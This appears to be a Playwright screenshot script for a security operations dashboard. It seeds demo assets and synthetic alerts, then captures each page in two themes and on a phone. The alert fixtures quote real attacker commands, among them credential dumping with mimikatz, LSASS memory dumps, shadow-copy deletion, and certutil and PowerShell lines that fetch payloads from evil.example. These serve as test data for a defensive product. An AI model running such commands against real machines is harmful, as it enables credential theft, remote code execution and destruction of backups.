/** Visual review: seeds a new customer through the real intake API, then screenshots every page in
 *  both themes and on a phone. Not part of the pass/fail suite (needs SHOTS, PROD_URL, ADMIN_LOGIN, INGEST_KEY). */
import { expect, test, type Page } from "@playwright/test";
import { firstLogin } from "./helpers";

const OUT = process.env.SHOTS ?? "";
test.skip(!OUT || !process.env.PROD_URL, "screenshots only");
test.use({ baseURL: process.env.PROD_URL, ignoreHTTPSErrors: true, colorScheme: "dark", viewport: { width: 1440, height: 900 } });
test.setTimeout(240_000);

const ASSETS = `name,kind,tier,depends_on
web-1,host,2,app-1
app-1,host,1,db-1;dc-1
db-1,host,1,
dc-1,host,0,
fin-ws-12,host,3,app-1
hr-ws-04,host,3,mail-1
mail-1,host,2,db-1
vpn-gw,host,1,dc-1
build-srv-2,host,3,
build-srv-3,host,3,
`;
const A = (title: string, severity: string, host: string, events: string[], extra: object = {}) => ({ title, severity, host, events, external_id: title, ...extra });
const ALERTS = [
  A("Credential dumping on web-1", "critical", "web-1", ["mimikatz.exe sekurlsa::logonpasswords"], { user: "jdoe", iocs: { domains: ["c2.evil.example"] } }),
  A("Shadow copy deletion on app-1", "critical", "app-1", ["vssadmin delete shadows /all /quiet"], { user: "svc_backup" }),
  A("Encoded PowerShell on dc-1", "high", "dc-1", ["powershell -enc SQBFAFgA"]),
  A("Payload download via certutil on fin-ws-12", "high", "fin-ws-12", ["certutil -urlcache -split -f http://evil.example/p.exe p.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://evil.example/s')"], { user: "mlee" }),
  A("Unexpected local account on hr-ws-04", "medium", "hr-ws-04", ["net user svc_sync Winter2026 /add"], { user: "rpatel" }),
  A("Ransomware precursor on hr-ws-04", "critical", "hr-ws-04", ["bcdedit /set {default} recoveryenabled no", "rename Q4-payroll.xlsx Q4-payroll.xlsx.locked"], { user: "rpatel" }),
  A("LSASS memory dump on mail-1", "critical", "mail-1", ["rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\temp\\l.dmp full"], { user: "svc_exchange" }),
  A("Domain discovery from vpn-gw", "medium", "vpn-gw", ["nltest /dclist:corp", "whoami /all"], { user: "contractor7" }),
  A("Backup agent activity", "low", "build-srv-2", ["C:\\Veeam\\backup-agent.exe --job nightly"]),
  A("Scheduled patching", "low", "build-srv-3", ["wuauclt.exe windows update patch-window KB5034441"]),
];

async function shot(page: Page, name: string, full = true) {
  await page.waitForLoadState("networkidle");
  await page.waitForTimeout(600); // charts finish measuring
  await page.screenshot({ path: `${OUT}/${name}.png`, fullPage: full });
}
const go = async (page: Page, path: string) => { await page.goto(path); await expect(page.locator("h1").first()).toBeVisible(); };
const theme = (page: Page, t: "dark" | "light") => page.evaluate((x) => { localStorage.setItem("secops.theme", x); document.documentElement.dataset.theme = x; }, t);

test("screens", async ({ page, request, browser }) => {
  const anon = await (await browser.newContext({ baseURL: process.env.PROD_URL, ignoreHTTPSErrors: true, viewport: { width: 1440, height: 900 }, colorScheme: "dark" })).newPage();
  await anon.goto("/login");
  await shot(anon, "d-login", false);

  await firstLogin(page, process.env.ADMIN_LOGIN!);
  await shot(page, "d-overview-empty");
  await go(page, "/settings#assets");
  await page.getByRole("button", { name: "Assets", exact: true }).click();
  await page.getByLabel("CSV file").setInputFiles({ name: "assets.csv", mimeType: "text/csv", buffer: Buffer.from(ASSETS) });
  await expect(page.getByText("10 assets imported.")).toBeVisible();

  const r = await request.post("/api/v1/alerts", { headers: { Authorization: `ApiKey ${process.env.INGEST_KEY}` }, data: { alerts: ALERTS } });
  expect(r.status()).toBe(202);
  await go(page, "/incidents");
  await page.getByRole("button", { name: /^All/ }).click();
  await expect(page.getByRole("link", { name: "Scheduled patching" })).toBeVisible({ timeout: 90_000 });
  await expect(page.getByRole("link", { name: "Backup agent activity" })).toBeVisible();
  await page.waitForTimeout(4000);

  await go(page, "/approvals");
  await page.getByRole("button", { name: /^Approve isolate host/ }).first().click(); // no EDR: shows the honest failure
  await expect(page.getByRole("status")).toContainText("did not run");
  await shot(page, "d-approvals");

  const case1 = async () => {
    await go(page, "/incidents");
    await page.getByRole("button", { name: /^All/ }).click();
    await page.getByRole("link", { name: "Credential dumping" }).click();
    await expect(page.getByRole("heading", { name: "Agent trace" })).toBeVisible();
    await page.waitForTimeout(800);
  };
  for (const [name, path] of [["overview", "/"], ["incidents", "/incidents"], ["reports", "/reports"], ["audit", "/audit"], ["integrations", "/integrations"], ["team", "/team"], ["settings-connectors", "/settings#connectors"], ["settings-start", "/settings#start"], ["platform", "/platform"]] as const) {
    await go(page, path);
    if (path.includes("#")) await page.reload();
    await shot(page, `d-${name}`);
  }
  await case1();
  await shot(page, "d-incident");

  await theme(page, "light");
  for (const [name, path] of [["overview", "/"], ["incidents", "/incidents"], ["reports", "/reports"], ["settings", "/settings#connectors"], ["platform", "/platform"]] as const) {
    await go(page, path);
    await shot(page, `l-${name}`);
  }
  await case1();
  await shot(page, "l-incident");

  await theme(page, "dark");
  await page.setViewportSize({ width: 390, height: 844 });
  for (const [name, path] of [["overview", "/"], ["incidents", "/incidents"], ["team", "/team"], ["reports", "/reports"]] as const) {
    await go(page, path);
    await shot(page, `m-${name}`);
  }
  await case1();
  await shot(page, "m-incident");
});
